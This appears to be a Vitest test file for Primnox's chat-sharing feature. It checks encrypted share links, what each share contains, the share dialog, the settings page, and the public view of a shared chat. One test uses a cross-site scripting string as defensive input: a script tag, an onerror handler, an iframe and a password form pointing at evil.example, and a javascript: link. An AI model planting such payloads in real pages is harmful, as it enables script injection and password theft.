import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { render, screen, waitFor } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { PrimnoxFluentProvider } from '@primnox/ui';
import { ShareChat } from '../src/app/ShareChat';
import { SharedChatsSection } from '../src/app/settings/SharedChatsSection';
import { chatToShare, makeShare, openShare, readShareLink, stopSharesOf, type SharedChat as Chat } from '../src/lib/shareChat';
import { hashToPlace } from '../src/web/place';
import { SharedChat } from '../src/web/SharedChat';

/* A server that keeps what it is sent, so what it could know can be looked at. */
let sent: { method: string; path: string; body: any }[] = [];
let list: unknown[] = [];
const kept = new Map<string, unknown>();
beforeEach(() => {
  sent = [];
  list = [];
  kept.clear();
  localStorage.clear();
  vi.stubGlobal('fetch', vi.fn(async (url: string, init: RequestInit = {}) => {
    const path = String(url).replace(/^https?:\/\/[^/]+/, '');
    const body = init.body ? JSON.parse(String(init.body)) : undefined;
    const method = init.method ?? 'GET';
    sent.push({ method, path: String(url), body });
    const json = (o: unknown, status = 200) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
    if (path.endsWith('/web/shares') && method === 'POST') {
      kept.set(body.id, body.body);
      return json({ id: body.id, expires_at: '2027-01-30T00:00:00Z' });
    }
    if (path.endsWith('/web/shares')) return json({ shares: list });
    if (path.endsWith('/conversations')) return json({ conversations: [{ id: 'conv_1', title: 'Trains to Pune' }] });
    const id = /\/shares\/([\w-]{22})$/.exec(path)?.[1];
    if (id && method === 'GET') return kept.has(id) ? json({ body: kept.get(id) }) : json({ error: 'This link doesn’t work any more.' }, 404);
    return json({ ok: true });
  }));
});
afterEach(() => vi.unstubAllGlobals());

const turn = (userText: string, assistantText: string, more = {}) => ({ userText, assistantText, ...more });
const chat = chatToShare('Trains to Pune', [turn('Which train?', 'The **Shatabdi**.', { createdAt: 5 }), turn('And back?', 'At 17:50.')], 1000);
const at = (link: string) => new URL(link);

describe('a link', () => {
  it('opens what was shared, and only the whole of it does', async () => {
    const { link, id } = await makeShare('conv_1', chat, 30);
    const read = readShareLink(at(link));
    expect(read).toEqual({ id, key: expect.stringMatching(/^[\w-]{43}$/) });
    expect(await openShare('https://s.example', read as never)).toEqual(chat);
    const other = { id, key: 'A'.repeat(43) };
    await expect(openShare('https://s.example', other)).rejects.toThrow(/can’t open the chat/);
    await expect(openShare('https://s.example', { id: 'B'.repeat(22), key: other.key })).rejects.toThrow(/doesn’t work any more/);
  });

  it('is all there is of the key: nothing that was sent has it, or a word of the chat', async () => {
    const { link } = await makeShare('conv_1', chat, null);
    const key = at(link).hash.slice(1);
    await openShare('https://s.example', readShareLink(at(link)) as never);
    const all = JSON.stringify(sent);
    expect(key).toHaveLength(43);
    for (const word of [key, 'Pune', 'Shatabdi', 'Which train', 'title']) expect(all).not.toContain(word);
    expect(Object.keys(sent[0]!.body).sort()).toEqual(['body', 'conversation_id', 'days', 'id']);
    expect(JSON.stringify({ ...localStorage })).not.toContain(key);
  });

  it('can’t be given another’s copy: each opens under its own number', async () => {
    const [a, b] = [await makeShare('conv_1', chat, 1), await makeShare('conv_1', { ...chat, title: 'Another' }, 1)];
    kept.set(a.id, kept.get(b.id));
    await expect(openShare('https://s.example', readShareLink(at(a.link)) as never)).rejects.toThrow(/can’t open/);
  });

  it('is told from the app’s own addresses, and from a broken one', () => {
    expect(readShareLink({ search: '', hash: '#/chat/conv_1' })).toBeNull();
    expect(readShareLink({ search: '?reset=1', hash: '#access_token=x' })).toBeNull();
    expect(readShareLink({ search: `?share=${'A'.repeat(22)}`, hash: '' })).toBe('broken');
    expect(readShareLink({ search: '?share=x', hash: `#${'k'.repeat(43)}` })).toBe('broken');
    expect(hashToPlace(`#${'k'.repeat(43)}`)).toBeNull();
  });
});

describe('what goes into it', () => {
  it('is what was said, and no file’s name, step, thinking or anything else', () => {
    const got = chatToShare('New Chat', [
      turn('', 'It is a rent agreement.', { assets: [{ name: 'rent-sam.pdf', sent: true }], thinking: 'secret thought', tools: [{ name: 'recall_memory' }] } as never),
      turn('Go on', 'Done.', { questions: [{ question: 'Which city?', answered: 'o1', options: [{ id: 'o1', label: 'Pune' }] }, { question: 'Skipped?', answered: null }], notes: [{ text: 'Quickly please' }] }),
      turn('', ''),
    ], 7);
    expect(got).toEqual({ v: 1, title: 'A chat with Primnox', made: 7, turns: [{ you: '(Sent a file)', primnox: 'It is a rent agreement.' }, { you: 'Go on\n\nWhich city?\nPune\n\nQuickly please', primnox: 'Done.' }] });
  });
});

const show = (ui: React.ReactNode) => render(<PrimnoxFluentProvider>{ui}</PrimnoxFluentProvider>);
const turns = [turn('Which train?', 'The Shatabdi.'), turn('And back?', 'At 17:50.')];

describe('the window', () => {
  it('sends nothing until it is asked to, and then gives the link once', async () => {
    show(<ShareChat open onClose={() => {}} conversationId="conv_1" title="Trains to Pune" turns={turns} />);
    expect(await screen.findByText(/The whole chat, 2 messages/)).toBeInTheDocument();
    expect(sent.some((s) => s.method === 'POST')).toBe(false);
    await userEvent.click(screen.getByRole('radio', { name: /Only the last message/ }));
    await userEvent.click(screen.getByRole('button', { name: 'Make a link' }));
    const box = (await screen.findByRole('textbox', { name: 'Link to this chat' })) as HTMLInputElement;
    const got = await openShare('https://s.example', readShareLink(at(box.value)) as never);
    expect(got.turns).toEqual([{ you: 'And back?', primnox: 'At 17:50.' }]);
    expect(sent.find((s) => s.method === 'POST')!.body.days).toBe(30);
    expect(screen.getByText(/can’t show it a second time/)).toBeInTheDocument();
  });

  it('says that there is a link already, and stops it', async () => {
    list = [{ id: 'A'.repeat(22), conversation_id: 'conv_1', created_at: '2026-12-31T00:00:00Z', expires_at: null }, { id: 'B'.repeat(22), conversation_id: 'conv_2', created_at: '2026-12-31T00:00:00Z', expires_at: null }];
    show(<ShareChat open onClose={() => {}} conversationId="conv_1" title="Trains" turns={turns} />);
    await userEvent.click(await screen.findByRole('button', { name: 'Stop that link' }));
    await waitFor(() => expect(sent.filter((s) => s.method === 'DELETE').map((s) => s.path.split('/').pop())).toEqual(['A'.repeat(22)]));
  });
});

describe('Settings', () => {
  it('lists the links by their chat’s name, and stops one', async () => {
    list = [{ id: 'A'.repeat(22), conversation_id: 'conv_1', created_at: '2026-12-31T00:00:00Z', expires_at: null }, { id: 'B'.repeat(22), conversation_id: 'conv_gone', created_at: '2026-12-31T00:00:00Z', expires_at: '2027-01-30T00:00:00Z' }];
    show(<SharedChatsSection />);
    expect(await screen.findByText('Trains to Pune')).toBeInTheDocument();
    expect(screen.getByText('A chat that isn’t in your list')).toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'Stop sharing Trains to Pune' }));
    await waitFor(() => expect(screen.queryByText('Trains to Pune')).toBeNull());
  });

  it('a deleted chat’s links are stopped, and no other chat is told of', async () => {
    stopSharesOf('conv_private');
    expect(sent).toEqual([]);
    await makeShare('conv_1', chat, 1);
    stopSharesOf('conv_1');
    await waitFor(() => expect(sent.at(-1)).toMatchObject({ method: 'DELETE', path: expect.stringMatching(/\/of\/conv_1$/) }));
  });
});

describe('the page others see', () => {
  const page = async (c: Chat | Record<string, unknown>) => {
    const { link } = await makeShare('conv_1', c as Chat, 1);
    return show(<SharedChat link={readShareLink(at(link)) as never} base="https://s.example" />);
  };

  it('shows it, says who didn’t check it, and reports it only after a second press', async () => {
    await page(chat);
    expect(await screen.findByRole('heading', { name: 'Trains to Pune' })).toBeInTheDocument();
    expect(await screen.findByText('Shatabdi')).toBeInTheDocument();
    expect(screen.getByText(/Primnox hasn’t checked what is in it/)).toBeInTheDocument();
    await userEvent.click(screen.getByRole('button', { name: 'Report this chat' }));
    expect(sent.some((s) => s.path.endsWith('/report'))).toBe(false);
    await userEvent.click(screen.getByRole('button', { name: 'Report it' }));
    expect(await screen.findByText(/Thank you/)).toBeInTheDocument();
  });

  it('runs nothing, asks for nothing and fetches nothing that is written in it', async () => {
    const evil = '<script>window.pwned=1</script><img src=x onerror="window.pwned=1"><iframe src="https://evil.example"></iframe><form action="https://evil.example"><input name="password" type="password"></form>\n\n[Sign in](javascript:alert(1)) ![p](https://evil.example/p.png)';
    const { container } = await page({ v: 1, title: evil, made: 1, turns: [{ you: evil, primnox: evil }] });
    await screen.findByRole('heading', { level: 1 });
    await waitFor(() => expect(container.textContent).toContain('Sign in'));
    expect((window as any).pwned).toBeUndefined();
    expect(container.querySelector('script, iframe, form, input, img[src^="http"], a[href^="javascript"]')).toBeNull();
  });

  it.each([[{ v: 2, turns: [] }], [{ v: 1, turns: 'x' }], [{ v: 1 }]])('says so when it is no chat it knows: %j', async (c) => {
    await page(c);
    expect(await screen.findByText(/newer Primnox/)).toBeInTheDocument();
  });

  it('says what is wrong with a link that isn’t whole, or doesn’t work any more', async () => {
    const { unmount } = show(<SharedChat link="broken" base="https://s.example" />);
    expect(await screen.findByText(/isn’t whole/)).toBeInTheDocument();
    unmount();
    show(<SharedChat link={{ id: 'Z'.repeat(22), key: 'k'.repeat(43) }} base="https://s.example" />);
    expect(await screen.findByText(/doesn’t work any more/)).toBeInTheDocument();
  });
});
